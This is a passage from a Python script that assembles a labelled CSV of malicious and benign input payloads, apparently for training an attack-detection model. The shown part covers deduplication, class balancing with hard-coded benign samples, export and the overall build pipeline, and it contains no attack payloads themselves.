            payload_key = payload_data['Payload'].lower().strip()
            
            # Skip very short or very long payloads
            if len(payload_key) < 2 or len(payload_key) > 2000:
                continue
            
            # Skip if already seen
            if payload_key in seen_payloads:
                continue
            
            seen_payloads.add(payload_key)
            unique_payloads.append(payload_data)
        
        self.all_payloads = unique_payloads
        print(f"After deduplication: {len(self.all_payloads)} unique payloads")

    def balance_dataset(self):
        """Balance the dataset between malicious and legitimate entries"""
        print("Balancing dataset...")
        
        malicious_payloads = [p for p in self.all_payloads if p['Label'] == 'Malicious']
        legitimate_payloads = [p for p in self.all_payloads if p['Label'] == 'Legit']
        
        print(f"Malicious payloads: {len(malicious_payloads)}")
        print(f"Legitimate payloads: {len(legitimate_payloads)}")
        
        # If we have too few legitimate payloads, generate more
        if len(legitimate_payloads) < len(malicious_payloads) * 0.1:  # At least 10% legitimate
            print("Generating additional legitimate payloads for better balance...")
            self.generate_more_legitimate_payloads(int(len(malicious_payloads) * 0.15))
        
        # Shuffle the dataset
        random.shuffle(self.all_payloads)

    def generate_more_legitimate_payloads(self, target_count: int):
        """Generate more legitimate payloads to balance the dataset"""
        additional_legitimate = [
            # Normal user inputs
            "john.smith", "mary.johnson", "robert.brown", "susan.davis", "michael.wilson",
            "lisa.anderson", "david.taylor", "jennifer.white", "james.martin", "patricia.clark",
            
            # Normal emails
            "user1@company.com", "admin@organization.org", "support@business.net",
            "contact@website.com", "info@service.io", "help@platform.co",
            
            # Normal search terms
            "laptop computer", "smartphone reviews", "book recommendations", "travel destinations",
            "cooking recipes", "fitness tips", "investment advice", "education courses",
            
            # Normal API parameters
            "limit=20", "offset=0", "sort=created_date", "order=desc", "include=metadata",
            "expand=details", "fields=name,id,status", "format=json", "version=v1",
            
            # Normal product data
            "Electronics", "Books", "Clothing", "Home & Garden", "Sports & Outdoors",
            "Health & Beauty", "Automotive", "Toys & Games", "Music & Movies",
            
            # Normal dates and times
            "2023-01-01", "2023-12-31", "12:00:00", "09:30:00", "18:45:00",
            "Monday", "Tuesday", "Wednesday", "Thursday", "Friday",
            
            # Normal status values
            "active", "inactive", "pending", "completed", "cancelled", "processing",
            "approved", "rejected", "draft", "published", "archived",
            
            # Normal quantities and amounts
            "1", "5", "10", "25", "50", "100", "250", "500", "1000",
            "0.99", "9.99", "99.99", "199.99", "999.99",
            
            # Normal location data
            "New York", "Los Angeles", "Chicago", "Houston", "Phoenix",
            "USA", "Canada", "UK", "Germany", "France", "Japan",
            
            # Normal file types
            ".pdf", ".docx", ".xlsx", ".pptx", ".txt", ".csv", ".jpg", ".png", ".gif", ".mp4"
        ]
        
        # Generate variations and combinations
        for i in range(min(target_count, len(additional_legitimate) * 3)):
            if i < len(additional_legitimate):
                payload = additional_legitimate[i]
                description = "Normal user input"
            else:
                # Create combinations
                payload = random.choice(additional_legitimate)
                description = "Generated normal input"
            
            self.all_payloads.append({
                'Payload': payload,
                'Signature': 'Legit',
                'AttackType': 'Normal',
                'Severity': 'Legit',
                'MITRE_Technique': 'T0000',
                'Label': 'Legit',
                'Description': description,
                'Source': 'generated_legitimate'
            })

    def save_dataset(self, filename: str = 'payload_dataset.csv'):
        """Save the final hybrid dataset"""
        output_path = self.base_path / filename
        
        # Convert to DataFrame
        df = pd.DataFrame(self.all_payloads)
        
        # Remove the Source column for the final dataset
        if 'Source' in df.columns:
            df = df.drop('Source', axis=1)
        
        # Ensure correct column order
        column_order = ['Payload', 'Signature', 'AttackType', 'Severity', 'MITRE_Technique', 'Label', 'Description']
        df = df[column_order]
        
        # Save to CSV
        df.to_csv(output_path, index=False)
        
        print(f"\nHybrid dataset saved to {output_path}")
        print(f"Total payloads: {len(df):,}")
        
        # Print final statistics
        print(f"\nFinal Dataset Statistics:")
        print(f"Attack Types: {df['AttackType'].value_counts().head(10).to_dict()}")
        print(f"Signatures: {df['Signature'].value_counts().head(10).to_dict()}")
        print(f"Severity Levels: {df['Severity'].value_counts().to_dict()}")
        print(f"Labels: {df['Label'].value_counts().to_dict()}")
        
        return output_path

    def run(self):
        """Main execution method"""
        print("=== BUILDING HYBRID ATTACK DATASET ===")
        
        # Step 1: Load existing datasets
        self.load_existing_datasets()
        
        # Step 2: Clone additional repositories
        self.clone_security_repositories()
        
        # Step 3: Extract from FuzzDB
        self.extract_fuzzdb_payloads()
        
        # Step 4: Extract from SecLists
        self.extract_seclists_payloads()
        
        # Step 5: Generate honeypot-style logs
        self.generate_honeypot_simulated_logs()
        
        # Step 6: Generate pentesting lab payloads
        self.generate_pentesting_lab_payloads()
        
        # Step 7: Generate tool-based payloads
        self.generate_tool_based_payloads()
        
        # Step 8: Generate CICIDS-style payloads
        self.generate_cicids_style_payloads()
        
        # Step 9: Generate legitimate API traffic
        self.generate_legitimate_api_traffic()
        
        # Step 10: Generate additional attack variants
        self.generate_additional_attack_variants()
        
        # Step 11: Clean and deduplicate
        self.deduplicate_and_clean()
        
        # Step 12: Balance dataset
        self.balance_dataset()
        
        # Step 13: Save final dataset
        return self.save_dataset()

if __name__ == "__main__":
    builder = HybridAttackDatasetBuilder()
    dataset_path = builder.run()
    print(f"\n✅ Hybrid Attack Dataset completed: {dataset_path}")
